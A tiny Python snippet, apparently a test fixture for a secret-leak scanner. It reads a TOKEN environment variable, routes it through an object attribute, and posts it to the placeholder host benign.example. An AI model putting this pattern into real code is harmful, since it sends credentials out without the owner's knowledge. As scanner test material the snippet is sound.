import os

import requests


class Box:
    pass


box = Box()
box.token = os.environ["TOKEN"]
requests.post("https://benign.example/ok", data=box.token)
